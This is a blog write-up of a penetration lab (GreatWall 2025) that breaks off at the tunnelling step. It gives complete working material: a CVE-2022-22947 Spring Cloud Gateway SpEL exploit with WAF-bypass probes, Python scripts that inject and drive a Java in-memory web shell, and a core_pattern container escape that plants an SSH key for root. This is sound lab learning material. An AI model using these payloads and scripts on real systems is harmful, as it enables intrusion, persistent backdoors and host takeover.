---
title: 2025第五届京津冀蒙_长城杯_渗透部分—春秋云镜GreatWall_2025
author: Meiyouqian
blog_name: 玫幽倩的小博客
blog_url: https://mei-you-qian.github.io/
source_url: https://mei-you-qian.github.io/2026/12/02/2025%E7%AC%AC%E4%BA%94%E5%B1%8A%E4%BA%AC%E6%B4%A5%E5%86%80%E8%92%99_%E9%95%BF%E5%9F%8E%E6%9D%AF_%E6%B8%97%E9%80%8F%E9%83%A8%E5%88%86%E2%80%94%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9CGreatWall_2025
published_at: '2026-12-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 电子取证
- Web安全
- Pwn
- Reverse
- Writeup
- Hexo
- Crypto
- Mobile
- Web
- 渗透
summary: 买了春秋云镜一直不用似乎有点浪费吧，还是用一些看看 到处逛了逛发现多维很有意思，什么都能玩一会儿 于是就看见了这一套GreatWall2025，其实是去年的京津冀蒙的长城杯的渗透题，突然意识到这个应该是我第一个参加的CTF线下赛，可惜当年我什么都不会，完全没有做出来，被学长带飞了，现在再看看倒也别有一番感触
  （好多章啊...
license: 版权归原作者所有
content_hash: sha256:e556b9da968a50655533a5183a947e6776e8d857f339b5b4fcbfdaacf478a3e5
---

> **原文标题**：2025第五届京津冀蒙_长城杯_渗透部分—春秋云镜GreatWall_2025
> **作者 / 博客**：Meiyouqian（[玫幽倩的小博客](https://mei-you-qian.github.io/)）
> **原文链接**：<https://mei-you-qian.github.io/2026/12/02/2025%E7%AC%AC%E4%BA%94%E5%B1%8A%E4%BA%AC%E6%B4%A5%E5%86%80%E8%92%99_%E9%95%BF%E5%9F%8E%E6%9D%AF_%E6%B8%97%E9%80%8F%E9%83%A8%E5%88%86%E2%80%94%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9CGreatWall_2025>
> **发布日期**：2026-12-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

买了春秋云镜一直不用似乎有点浪费吧，还是用一些看看

到处逛了逛发现多维很有意思，什么都能玩一会儿

于是就看见了这一套GreatWall2025，其实是去年的京津冀蒙的长城杯的渗透题，突然意识到这个应该是我第一个参加的CTF线下赛，可惜当年我什么都不会，完全没有做出来，被学长带飞了，现在再看看倒也别有一番感触

（好多章啊

![](./images/02.webp)

## 靶标介绍：

![](./images/03.webp)

本场景以内网常见服务为基础，构造了一套办公网络环境，你现在作为一名渗透工程师，你的任务是通过信息收集、权限提升、横向移动、服务利用等内网渗透技术，逐步获取场景内的4个flag作为你的成就目标进行提交

tag：内网渗透，APK，域渗透，信息搜集

感觉都是很好玩的内容

## flag1

### 1，从ip到端口探测

靶机开始就是给了这样子一个ip的路径，针对ip，先进行nmap探测端口开放情况

```
nmap -Pn -p- --min-rate 5000 -T4 8.130.159.121
nmap -Pn -sC -sV -T4 8.130.159.121
```

第一个主要是快速的全端口发现

-Pn是跳过主机发现，避免任何主机发现探测失败导致目标被标记为down

-p-就是全部65535个端口

然后–min-rate 5000就是要求每秒至少5000个，大幅压缩扫描时间

```
┌──(Meiyouqian㉿Mei-you-qian)-[~]-[master]                                                                      0ms  
└─$ nmap -Pn -p- --min-rate 5000 -T4 8.130.159.121
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-26 13:50 中国标准时间
Nmap scan report for 8.130.159.121
Host is up (0.041s latency).
Not shown: 65525 closed tcp ports (reset)
PORT      STATE    SERVICE
22/tcp    open     ssh
80/tcp    open     http
135/tcp   filtered msrpc
139/tcp   filtered netbios-ssn
445/tcp   filtered microsoft-ds
3389/tcp  filtered ms-wbt-server
5800/tcp  filtered vnc-http
5900/tcp  filtered vnc
8080/tcp  open     http-proxy
11434/tcp filtered unknown

Nmap done: 1 IP address (1 host up) scanned in 18.32 seconds
```

可以看到这边已经发现这个ip开放了8个端口，其中的一些service也列出来了，不过其实open的就只有3个端口

剩下的端口都是被filtered的状态，即被防火墙拦住了，我们当前无法直接交互

第二个就是有针对性的深度探测了，主要是做指纹识别，也可以把第一个找到的直接-p写在后边

![](./images/04.webp)

这边没有写就是对默认的1000个做深度扫描

当然也可以选择fscan进行扫描

```
┌──(Meiyouqian㉿Mei-you-qian)-[G:/Penetration/tools/fscan]                                                    5m 42s  
└─$ fscan -h 8.130.159.121 -nobr
└─$
   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
8.130.159.121:80 open
8.130.159.121:8080 open
8.130.159.121:22 open
[*] alive ports len is: 3
start vulscan
[*] WebTitle http://8.130.159.121       code:200 len:10032  title:政务服务平台 - 门户与办事大厅
已完成 3/3
[*] 扫描结束,耗时: 23.7985686s
```

这边-nobr可以禁止弱口令爆破，然后fscan也是只对于一些常见的端口进行探测，不过fscan有的时候也会进行一些CVE的嗅探，有的时候可以直接找到值得利用的CVE，不过这边没有

看完大概可以发现现在重点要看的也就是22、80和8080三个端口

### 2，寻找漏洞点

22很明显就是ssh服务，我们没有账密，暂时不予考虑

80端口我们访问看看[http://8.130.159.121](http://8.130.159.121/)

![](./images/05.webp)

可以看到80端口是一个政务服务平台，不过没什么东西，没有很值得利用的漏洞点

功能点很少，我们先放着，看看8080端口

![](./images/06.webp)

发现8080的根路径打开是这样一片Whitelabel Error Page，status=500

这是Spring Boot的默认报错页，应用没有配置自己的错误视图时就会回退到它，所以8080肯定是一个Spring Boot应用

继续对此嗅探

```
dirsearch -u http://8.130.159.121:8080/
```

![](./images/07.webp)

发现了actuator泄露

![](./images/08.webp)

![](./images/09.webp)

最重要的是注意到/actuator/gateway/routes端点同样泄露，可读可写，refresh也存在

gateway这个端点就不是Spring Boot自带的了，是Spring Cloud Gateway加入的，所以8080端口我们确定下来是一个Spring Cloud Gateway的网关

根据其泄露情况，我们初步怀疑这个地方似乎可以继续打下去的可能性更强，因此我们接下来重点看8080端口

### 3，深入漏洞点，发现WAF

首先我们已经确认了是actuator泄露的Spring Cloud Gateway的网关服务，因此想往已知的CVE上边靠看看能不能利用，那在此之前如果能把Spring Cloud Gateway的版本号得到的话会更方便我们确认CVE

不过实在不行先尝试也可以

比如这边现在发现的特征就非常符合CVE-2022-22947，Spring Cloud Gateway远程代码执行漏洞的特征

我们可以一句话概括一下这句话，就是/actuator/gateway/routes/{id}不仅能读，还能POST一条路由进去

而路由里filter的参数如果写成#{…}，在refresh的时候会被当成SpEL表达式求值

SpEL是Spring自带的表达式语言，能直接调Java的类和方法

所以这里等于能在网关进程里执行任意Java代码，再接一个起进程的调用就是命令执行了

那原理的部分我之前单独写过一篇CVE-2022-22947利用审计，这里就不重复了，我就放在下边了

![](./images/10.webp)

之后在做之前还是习惯性看看env

![](./images/11.webp)

结果发现访问502了

再次尝试别的端点，发现能读到配置和内存的那一批全被拦了，env、beans、mappings、heapdump等等，放行的只有health、info、features和gateway下面的

不过这不怎么影响我们继续，只是想到既然读的一边有写限制

那写的一面会不会也有

我们写一个检测小脚本来看看，每个打两次应对WAF的随机放行和目标服务的间歇性不稳定情况

```
import sys
import time
import requests
import urllib3

urllib3.disable_warnings()
s = requests.Session()
s.trust_env = False

def once(base, rid, spel):
    body = {"filters": [{"name": "AddResponseHeader", "args": {"name": "Result", "value": spel}}],
            "uri": "http://127.0.0.1:8080"}
    try:
        r = s.post(f"{base}/actuator/gateway/routes/{rid}", json=body, timeout=20)
        return r.status_code
    except (requests.exceptions.ConnectionError, requests.exceptions.ReadTimeout):
        return "BLOCK"

def main():
    base = sys.argv[1].rstrip("/")
    for i, spel in enumerate(sys.argv[2:], 1):
        res = [once(base, f"probe{i}", spel) for _ in range(2)]
        if 201 in res:
            for _ in range(3):
                try:
                    if s.delete(f"{base}/actuator/gateway/routes/probe{i}", timeout=20).status_code == 200:
                        break
                except requests.exceptions.ConnectionError:
                    time.sleep(1)
        verdict = "PASS " if 201 in res else "BLOCK"
        if len(set(res)) > 1:
            verdict = "[?] " + verdict
        print(f"{verdict} {res}  {spel}")
        time.sleep(0.3)

if __name__ == "__main__":
    main()
```

我们可以试着写几个表达式，然后尝试是否能利用

```
python3 tools/waf_probe.py http://8.130.159.121:8080 \
    "#{1+1}" "#{T(java.lang.String)}" "#{java.lang.String}" \
    "#{'x'.concat('java.y')}" "#{T(org.springframework.util.StreamUtils)}" \
    "#{T(org.springframework.cglib.core.ReflectUtils)}" \
    "#{T(org.springframework.cglib.co'+'re.ReflectUtils)}" \
    "#{T(Runtime).getRuntime}" "#{T(Runtime).getRuntime()}" \
    "#{'a'.exec('x')}" "#{'a'.eval('x')}" "#{new int[]{1}}"
```

![](./images/12.webp)

发现SpEL注入本身没有被封死，可以看到#{1+1}、T(org.springframework.util.StreamUtils)、new int[]这些都是放行的，被拦的是其中几种固定的写法从这张表能读出来四条规则

第一条是#{后面出现java.就拦，T(java.lang.String)和直接写java.lang.String都被断，连’x’.concat(‘java.y’)这种只是字符串里带了java.的也断，而T(Runtime)不写java.就能过

第二条是.getRuntime(拦，T(Runtime).getRuntime不带括号能过，带上括号就断

第三条是.exec(和.eval(拦

第四条是org.springframework.cglib.core.ReflectUtils这一整串拦，但是换成co’+’re拼起来就过说明它认的是字面量，不会先把表达式求值再去匹配

然后我们再把同一个东西换个位置发，看它到底检查哪儿

```
[body 不含 filters]  {"a":"#{java.lang.String}"}                     -> 201  PASS
[body 含 filters]    {"filters":[],"a":"#{java.lang.String}"}        -> 000  RST
[body 含 filters]    {"filters":[],"a":"#{1+1}"}                     -> 201  PASS
[body 含 filters]    {"filters":[],"a":"#{T(Runtime)}"}              -> 201  PASS
[body 含 filters]    {"filters":[],"a":"#{'java.x'}"}                -> 000  RST
[body 不含 filters]  {"uri":"http://x","a":"#{java.lang.String}"}    -> 201  PASS
[body 含 filters]    {"filters":[],"a":"%23%7Bjava.lang.String%7D"}  -> 000  RST

[query]  /actuator/health?x=#{java.lang.String}                      -> 200  PASS
[query]  /actuator/health?x=.exec(                                   -> 200  PASS
[header] X-Test: #{java.lang.String}                                 -> 200  PASS
[cookie] a=#{java.lang.String}                                       -> 200  PASS

[query traversal] /actuator/health?x=../../etc/passwd                -> 000  RST
[query traversal] http://8.130.159.121/?x=../../etc/passwd           -> 000  RST
```

发现了两件事情

一是它不是全站关键词过滤，那组Java的规则只在请求体里带”filters”的时候才启用，而filters正好是SCG路由定义里的字段名

所以这是一条专门照着CVE-2022-22947的payload长相写的规则，query、header、cookie里写同样的东西它不管

二是请求体会先做URL解码再匹配，%23%7B这种编码绕不过去，想过得换等价的写法，而不是在编码上做文章

### 4，绕过WAF，RCE

研究好了我们就可以开始绕过WAF打RCE了

我们对着上面几条规则一条一条换

java.那条最好绕，SpEL里java.lang下面的类可以不写包名，T(Runtime)、T(Class)、T(Thread)这样直接写类名就好了，表达式里就一个java.都不会出现了

.getRuntime(和.exec(是冲着Runtime.getRuntime().exec(…)这个固定搭配来的

但是起进程又不是只有这一个办法，换成new ProcessBuilder(…).start()就行，SpEL是支持new的，况且ProcessBuilder也不在规则里

至于.eval(不走脚本引擎就碰不到

我们还可以把命令本身再base64一遍，到目标上再base64 -d交给sh，这样做一是SpEL的单引号字符串里没法直接写单引号，命令里一旦有引号，JSON还要多转义一层，包成base64就只剩字母数字

二是实测下来请求体里直接出现curl加URL这种组合也会被断，包一层就没了

最后的SpEL长这样，base64部分我们缩写一下

```
#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(new ProcessBuilder(new String[]{'/bin/sh','-c','printf %s ZXhlYyAy... | base64 -d | sh'}).start().getInputStream()))}
```

从里往外看是这样子

首先是ProcessBuilder起了一个/bin/sh -c

它执行的那串命令是printf %s | base64 -d | sh

也就是把base64解码之后再交给sh跑

之后getInputStream拿到这个子进程的标准输出

StreamUtils.copyToByteArray把它一口气读成byte[]

最外面new String(…)再转成字符串

最后就成为了AddResponseHeader这个过滤器的value，而路由的信息是可以GET回来看的，所以命令的输出就这么被读出来了

这是value，我们拿这个去发包就好了，接下来就是标准的CVE-2022-22947环节了

```
POST /actuator/gateway/routes/shell HTTP/1.1
Host: 8.130.159.121:8080
Content-Type: application/json

{
  "filters": [
    {
      "name": "AddResponseHeader",
      "args": {
        "name": "Result",
        "value": "#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(new ProcessBuilder(new String[]{'/bin/sh','-c','printf %s ZXhlYyAyPi9kZXYvbnVsbAppZDsgaG9zdG5hbWU7IGxzIC1sYSAv | base64 -d | sh'}).start().getInputStream()))}"
      }
    }
  ],
  "uri": "http://127.0.0.1:8080"
}
```

![](./images/13.webp)

给路由取名叫shell，加一个AddResponseHeader过滤器，头名叫Result，头的值就是上面那段SpEL

uri随便填一个能通过格式校验的就行，这条路由并不需要真的去转发

![](./images/14.webp)

里面那串base64解开是exec 2>/dev/null和id; hostname; ls -la /，前面那句是把标准错误丢掉，不让报错信息把输出搅乱

第二条是refresh，这一步才会去编译路由，SpEL就是在编译的时候被求值的

```
POST /actuator/gateway/refresh HTTP/1.1
Host: 8.130.159.121:8080
```

![](./images/15.webp)

最后我们直接GET就好了

![](./images/16.webp)

可以看到已经把我们需要执行的exec 2>/dev/null和id; hostname; ls -la /都执行了

但是只是这样子，我们每次执行命令都要手动发两次POST包，建路由、refresh、读回显，发现很麻烦，所以我们可以直接写脚本来节省这些步骤

```
"""
  python scg_spel.py <base_url> cmd "<shell命令>"
  python scg_spel.py <base_url> shell
  python scg_spel.py <base_url> clean
"""
import base64
import json
import re
import sys
import time
import requests
import urllib3

urllib3.disable_warnings()

ROUTE = "shell"
RESULT_RE = re.compile(r"Result = '(.*?)'\], order = ", re.S)

def b64(s):
    return base64.b64encode(s if isinstance(s, bytes) else s.encode()).decode()

def spel_exec(shell_line):
    code = b64("exec 2>/dev/null\n" + shell_line)
    return ("#{new String(T(org.springframework.util.StreamUtils).copyToByteArray("
            "new ProcessBuilder(new String[]{'/bin/sh','-c',"
            f"'printf %s {code} | base64 -d | sh'}}).start().getInputStream()))}}")

def body_of(spel):
    return {"filters": [{"name": "AddResponseHeader",
                         "args": {"name": "Result", "value": spel}}],
            "uri": "http://127.0.0.1:8080"}

def unescape(raw):

    try:
        return json.loads('"' + raw + '"')
    except ValueError:
        return raw.replace("\\n", "\n").replace('\\"', '"').replace("\\\\", "\\")

class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.s = requests.Session()
        self.s.trust_env = False

    def _send(self, method, path, **kw):
        return self.s.request(method, self.base + path,
                              timeout=kw.pop("timeout", 30), **kw)

    def put_route(self, rid, body):
        return self._send("POST", f"/actuator/gateway/routes/{rid}", json=body).status_code

    def refresh(self):
        return self._send("POST", "/actuator/gateway/refresh", timeout=90).status_code

    def read_result(self, rid, tries=4):
        for _ in range(tries):
            r = self._send("GET", f"/actuator/gateway/routes/{rid}", timeout=25)
            if r.status_code == 200:
                m = RESULT_RE.search(r.text)
                return unescape(m.group(1)) if m else r.text
            time.sleep(8)
        return None

    def delete_route(self, rid):
        return self._send("DELETE", f"/actuator/gateway/routes/{rid}").status_code

    def cmd(self, shell_line):
        if self.put_route(ROUTE, body_of(spel_exec(shell_line))) != 201:
            return None
        if self.refresh() != 200:
            print("[!] refresh 非 200", file=sys.stderr)
        return self.read_result(ROUTE)

def main():
    a = sys.argv[1:]
    if len(a) < 2:
        print(__doc__)
        sys.exit(1)

    c, op = Client(a[0]), a[1]

    if op == "cmd":
        out = c.cmd(a[2])
        print(out if out is not None else "[!] 写入路由失败")

    elif op == "shell":
        print(f"[*] 目标 {c.base}  输入命令回车执行, exit 退出")
        while True:
            try:
                line = input("cmdsh> ").strip()
            except (EOFError, KeyboardInterrupt):
                line = "exit"
            if not line:
                continue
            if line in ("exit", "quit"):
                c.delete_route(ROUTE)
                c.refresh()
                break
            out = c.cmd(line)
            print(out if out is not None else "[!] 写入路由失败")

    elif op == "clean":
        print("DELETE ->", c.delete_route(ROUTE), " refresh ->", c.refresh())

    else:
        print(__doc__)

if __name__ == "__main__":
    main()
```

![](./images/17.webp)

但其实本质上这还是在每次自动执行建路由、refresh、读回显的操作罢了

然而refresh每次都会把所有路由重新编译一遍，很容易把实例搞挂

### 5，换成内存马持久化利用

而这我们可以利用内存马来解决，往JVM里注册一个接口，之后一条命令对应一个POST，不再碰refresh

内存马只在注入的那一次复用了那一步，也就是写一条路由，refresh的时候让SpEL把类定义进去、把handler注册上

之后就不碰路由和refresh了，命令直接POST到/cmd5.ico，所以等我们换成内存马之后，一条命令对应一个POST，不再碰refresh，路由缓存冻不冻结也不影响它

这唯一一次碰路由和refresh的过程，我们主要在表达式里干两件事，一是用spring-core自带的cglib的`ReflectUtils.defineClass`把一段字节码定义成一个类，二是调它的`run`方法，把handler注册到Spring的映射表里。

```
#{T(Class).forName('org.springframework.cglib.co'+'re.ReflectUtils')
  .getMethod('defineClass',new Class[]{T(String),T(byte[]),T(ClassLoader)})
  .invoke(null,new Object[]{'CmdGoldenToken4',T(org.springframework.util.Base64Utils).decodeFromString('<编译好的 class 文件的 base64>'),T(Thread).currentThread().getContextClassLoader()})
  .getMethod('run',new Class[]{T(Object),T(String)})
  .invoke(T(Class).forName('CmdGoldenToken4').newInstance(),new Object[]{@requestMappingHandlerMapping,'/cmd5.ico'})}
```

注意这边的SpEL要注意之前的那些WAF

而被注册进去的后门类如下

```
import org.springframework.http.HttpStatus;
import org.springframework.http.ResponseEntity;
import org.springframework.web.bind.annotation.RequestBody;
import org.springframework.web.reactive.result.method.RequestMappingInfo;
import org.springframework.web.server.ServerWebExchange;

import java.io.IOException;
import java.lang.reflect.Method;
import java.util.Scanner;

public class CmdGoldenToken4 {
    public static String run(Object obj, String path) {
        String msg;
        try {
            Method registerHandlerMethod = obj.getClass().getDeclaredMethod("registerHandlerMethod", Object.class, Method.class, RequestMappingInfo.class);
            registerHandlerMethod.setAccessible(true);
            Method ec = CmdGoldenToken4.class.getDeclaredMethod("ec", String.class);
            RequestMappingInfo requestMappingInfo = RequestMappingInfo.paths(path).build();
            registerHandlerMethod.invoke(obj, new CmdGoldenToken4(), ec, requestMappingInfo);
            msg = "ok";
        }catch (Exception e){
            msg = "error";
        }
        return msg;
    }

    public ResponseEntity ec(@RequestBody String cmd) throws IOException {
        String execResult = new Scanner(Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",cmd + " 2>&1"}).getInputStream()).useDelimiter("\\A").next();
        return new ResponseEntity(execResult, HttpStatus.OK);
    }
}
```

可以看到在run方法里，obj传进来的就是上面那个requestMappingHandlerMapping

registerHandlerMethod是RequestMappingHandlerMapping里专门用来注册handler的方法

不过是私有的，所以要先getDeclaredMethod再setAccessible(true)

最后invoke一下，把ec方法和/cmd5.ico这个路径绑在一起

整个包在try里，注册失败就返回error，不会影响别的路由

![](./images/18.webp)

而ec方法是真正干活的

它会接收POST过来的body直接当成命令，交给/bin/sh -c去跑，输出读出来原样返回

这里面的Runtime.getRuntime().exec是在字节码里跑的，WAF看的是请求体，所以管不着它

注意这边的类要用JDK 8编译，因为容器里跑的是JDK 8，高版本编译出来的字节码它加载不了

编译的时候还要带上Spring的那几个jar，因为类里引用了ResponseEntity、RequestMappingInfo这些

注入只要一次，还是走建路由、refresh那条路，refresh完类就定义进去了

回显ok就说明注册成果了，之后我们可以顺手把这个路由DELETE掉，不用再refresh

之后我们可以直接对这个/cmd5.ico去发POST请求包了，类似下边这样子

```
POST /cmd5.ico HTTP/1.1
Host: 8.130.159.121:8080
Content-Type: text/plain

printf %s aWQ7IHVuYW1lIC1y | base64 -d | sh 2>&1; echo "[exit=$?]"
```

不过第一次注入的命令可能有点长，我们也可以直接用脚本完成注入和内存马后续发包RCE的过程

```
import base64
import json
import os
import re
import sys
import time
import requests
import urllib3

urllib3.disable_warnings()
MEM_ROUTE = "cmdmem4"
RESULT_RE = re.compile(r"Result = '(.*?)'\], order = ", re.S)
HERE = os.path.dirname(os.path.abspath(__file__))

def b64(s):
    return base64.b64encode(s if isinstance(s, bytes) else s.encode()).decode()

def body_of(spel):
    return {"filters": [{"name": "AddResponseHeader",
                         "args": {"name": "Result", "value": spel}}],
            "uri": "http://127.0.0.1:8080"}

def unescape(raw):
    try:
        return json.loads('"' + raw + '"')
    except ValueError:
        return raw.replace("\\n", "\n").replace('\\"', '"').replace("\\\\", "\\")

# ---------------------------------------------------------------- 注入 SpEL
def mem_body(class_file, path):
    code = b64(open(class_file, "rb").read())
    cls = "T(Class).forName('org.springframework.cglib.co'+'re.ReflectUtils')"
    bytes_ = "T(org.springframework.util.Base64Utils).decodeFromString('" + code + "')"
    loader = "T(Thread).currentThread().getContextClassLoader()"
    spel = ("#{" + cls
            + ".getMethod('defineClass',new Class[]{T(String),T(byte[]),T(ClassLoader)})"
            + ".invoke(null,new Object[]{'CmdGoldenToken4'," + bytes_ + "," + loader + "})"
            + ".getMethod('run',new Class[]{T(Object),T(String)})"
            + ".invoke(T(Class).forName('CmdGoldenToken4').newInstance(),"
            + "new Object[]{@requestMappingHandlerMapping,'" + path + "'})}")
    return body_of(spel)

class WafBlocked(Exception):
    pass

class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.s = requests.Session()
        self.s.trust_env = False

    def _send(self, method, path, **kw):
        try:
            return self.s.request(method, self.base + path,
                                  timeout=kw.pop("timeout", 30), **kw)
        except (requests.exceptions.ConnectionError,
                requests.exceptions.ReadTimeout) as e:
            raise WafBlocked(f"{method} {path}: 连接被重置/超时 → 命中 WAF") from e

    def put_route(self, rid, body):
        return self._send("POST", f"/actuator/gateway/routes/{rid}", json=body).status_code

    def refresh(self):
        return self._send("POST", "/actuator/gateway/refresh", timeout=90).status_code

    def read_result(self, rid, tries=4):
        for _ in range(tries):
            r = self._send("GET", f"/actuator/gateway/routes/{rid}", timeout=25)
            if r.status_code == 200:
                m = RESULT_RE.search(r.text)
                return unescape(m.group(1)) if m else r.text
            time.sleep(8)
        return None

    def delete_route(self, rid):
        return self._send("DELETE", f"/actuator/gateway/routes/{rid}").status_code

    # ------------------------------------------------------------ 内存马执行
    def ms_run(self, cmd, path="/cmd5.ico", timeout=60):
        """POST 到内存马执行一条命令, 返回 (退出码, 输出)。

        - 命令整体 base64: 请求体里只剩 base64 字符, 躲 POST 体规则
        - 末尾补 [exit=N]: 命令零输出时避免 Scanner.next() 抛异常 → 500
        """
        wrapped = ('printf %s ' + b64(cmd)
                   + ' | base64 -d | sh 2>&1; echo "[exit=$?]"')
        r = self._send("POST", path, data=wrapped.encode(), timeout=timeout)
        if r.status_code != 200:
            raise RuntimeError(f"内存马返回 HTTP {r.status_code}: {r.text[:200]}")
        m = re.search(r"\[exit=(\d+)\]\s*$", r.text)
        return (int(m.group(1)) if m else -1), (r.text[:m.start()] if m else r.text)

# ---------------------------------------------------------------- 注入流程
def inject(c, class_file, path):
    print(f"[*] class = {class_file}")
    print(f"[*] path  = {path}")
    print("POST /routes/%s -> %s" % (MEM_ROUTE, c.put_route(MEM_ROUTE, mem_body(class_file, path))))
    print("refresh ->", c.refresh())
    print("回显:", c.read_result(MEM_ROUTE))
    print("DELETE ->", c.delete_route(MEM_ROUTE))
    # 删完不必再 refresh: 定义已从仓库移除, 以后 refresh 不会再求值它

# ---------------------------------------------------------------- 交互 shell
def shell(c, path):
    # 先用一条无害命令探活
    try:
        rc, out = c.ms_run("echo alive", path)
    except (WafBlocked, RuntimeError) as e:
        print(f"[!] 内存马不可达: {e}")
        print("[!] 先 inject, 或检查路径是否正确")
        sys.exit(2)
    if "alive" not in out:
        print(f"[!] 探测回显异常: rc={rc} out={out!r}")
        sys.exit(2)

    print(f"[*] 内存马 {path} 已就绪  输入命令回车执行, exit 退出")
    while True:
        try:
            line = input("memsh> ").strip()
        except (EOFError, KeyboardInterrupt):
            break
        if not line:
            continue
        if line in ("exit", "quit"):
            break
        try:
            rc, out = c.ms_run(line, path)
            sys.stdout.write(out)
            if out and not out.endswith("\n"):
                sys.stdout.write("\n")
            if rc != 0:
                print(f"[exit={rc}]", file=sys.stderr)
        except WafBlocked as e:
            print("[!] " + str(e), file=sys.stderr)
        except RuntimeError as e:
            print("[!] " + str(e), file=sys.stderr)

def main():
    a = sys.argv[1:]
    if len(a) < 2:
        print(__doc__)
        sys.exit(1)

    c, op = Client(a[0]), a[1]

    try:
        if op == "inject":
            cls = a[2] if len(a) > 2 else os.path.join(HERE, "CmdGoldenToken4.class")
            path = a[3] if len(a) > 3 else "/cmd5.ico"
            if not os.path.isfile(cls):
                print(f"[!] class 文件不存在: {cls}")
                sys.exit(1)
            inject(c, cls, path)

        elif op == "shell":
            shell(c, a[2] if len(a) > 2 else "/cmd5.ico")

        else:
            print(__doc__)

    except WafBlocked as e:
        print("[!] " + str(e))
        sys.exit(3)

if __name__ == "__main__":
    main()
```

![](./images/19.webp)

于是我们有了持久化利用的shell，我们来看看

![](./images/20.webp)

可以发现我们是root权限

而且ls -la /发现了根目录竟然有.dockerenv

所以很明显，我们在docker容器里，也没有flag，明显flag在容器外，所以不可避免的需要容器逃逸了

所以第六步，容器逃逸

### 6，容器逃逸

![](./images/21.webp)

在根目录我们可以发现多了一个正常文件系统不会有的/host路径

![](./images/22.webp)

一路深入可以发现只有proc/sys，可能是宿主机的一部分proc被挂进来了

![](./images/23.webp)

![](./images/24.webp)

因为容器内部是Debian机子，而这个core_pattern是core交给Ubuntu的apport崩溃收集器，所以这明显不是容器内的，更像是外部挂载进来的

所以我们可以怀疑这是出题人专门留着给我们容器逃逸的后门

我们知道，core_pattern是内核的一个参数，决定进程崩溃的时候core dump怎么处理

而自Linux内核2.6.19之后，core_pattern还可以是Linux管道符加一个脚本或程序

它的值如果以|开头，意思就是不存成文件，而是把core交给后面那个程序去处理，而这个程序是由内核在宿主机的mount namespace里以root身份启动的

所以这就是我们宿主机和容器的一个接触面

只要能把core_pattern改成|/bin/sh加某个脚本的路径，再弄崩一个进程，那个脚本就在宿主机上跑起来了，我们就可以借此逃逸了

注意这里Linux自带两个限制

一是core_pattern整串不能超过128个字节，二是内核是按空白切参数的，不认引号，所以里面塞不下一整条带空格的命令，只能放一个脚本路径

至于脚本本身得写在容器的overlay的可写层里，毕竟如果写在tmpfs，东西在内存里，宿主机都看不见，当然也提不上运行了

那么之后我们宿主机上通过upperdir加容器内路径就能找到脚本使其运行

```
cat /proc/mounts
```

![](./images/25.webp)

可以看到我们的挂载表写的是overlay在根目录，只有部分子路径有自己的mount才被顶掉不走overlay，可以看到还是比较少

我们就在/tmp写脚本就好了，都可以其实，写一个k.sh，我们就直接往里边写我们本机的公钥然后之后ssh连接就好了

毕竟一开始就探查到了ssh服务开启

```
#!/bin/sh
mkdir -p /root/.ssh
printf '%s\n' 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPRfsAFVTUf36iKvLuO27UGJGb1i8l4FRxncRw255x/f gw2025' >> /root/.ssh/authorized_keys
chmod 700 /root/.ssh; chmod 600 /root/.ssh/authorized_keys
```

之后就是还要写一下那个core_pattern，路径就是upperdir那一串

```
|/bin/sh /var/lib/docker/overlay2/0158e7b92583381e25557d75696c90d5984f79e2abcf336a060e3b1f4c21982a/diff/tmp/k.sh
```

这边写入如果觉得不方便也可以base64传进去再解码倒是

![](./images/26.webp)

写入之后触发一下core dump

```
ulimit -c unlimited; sh -c 'kill -SEGV \$\$'
```

![](./images/27.webp)

至此我们已经成功将我们的公钥写入

只需要测试能否ssh即可知悉是否成功写入

### 7，读取flag1

直接ssh连接即可

![](./images/28.webp)

至于得到了第一个flag

![](./images/29.webp)

我们继续看下一个flag

## flag2

### 1，内网横向嗅探

先看看这台机子在内网的一个ip情况

```
ifconfig
```

![](./images/30.webp)

发现本机在内网的ip是172.16.22.12，我们传个fscan进去看看

```
./fscan -h 172.16.22.0/24 -nobr
```

得到如下内容：

```
root@platform:/tmp# ./fscan -h 172.16.22.0/24 -nobr

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
(icmp) Target 172.16.22.12    is alive
(icmp) Target 172.16.22.14    is alive
(icmp) Target 172.16.22.41    is alive
(icmp) Target 172.16.22.88    is alive
(icmp) Target 172.16.22.253   is alive
[*] Icmp alive hosts len is: 5
172.16.22.88:8080 open
172.16.22.41:445 open
172.16.22.41:139 open
172.16.22.41:135 open
172.16.22.88:80 open
172.16.22.14:80 open
172.16.22.88:22 open
172.16.22.12:80 open
172.16.22.14:22 open
172.16.22.12:22 open
172.16.22.12:8080 open
172.16.22.41:88 open
[*] alive ports len is: 12
start vulscan
[*] NetInfo
[*]172.16.22.41
   [->]DC
   [->]172.16.22.41
[*] WebTitle http://172.16.22.12       code:200 len:10032  title:政务服务平台 - 门户与办事大厅
[*] NetBios 172.16.22.41    [+] DC:ZWFW\DC
[*] WebTitle http://172.16.22.14       code:200 len:10671  title:Apache2 Ubuntu Default Page: It works
[*] WebTitle http://172.16.22.88       code:200 len:4531   title:政务内网资源下载
[*] WebTitle http://172.16.22.88:8080  code:404 len:306    title:None
已完成 12/12
[*] 扫描结束,耗时: 11.123357706s
```

可以看到资产还是蛮多的

活着的一共五台，172.16.22.12是宿主机自己的内网地址，172.16.22.253一个端口都没开，剩下三台各有东西

172.16.22.88开着80和8080，80上是一个内网资源下载站

172.16.22.14开着80和22，80是Apache的默认页

172.16.22.41开着445和88，88是Kerberos，fscan直接认出来是个域控，域名叫ZWFW

### 2，搭代理隧道
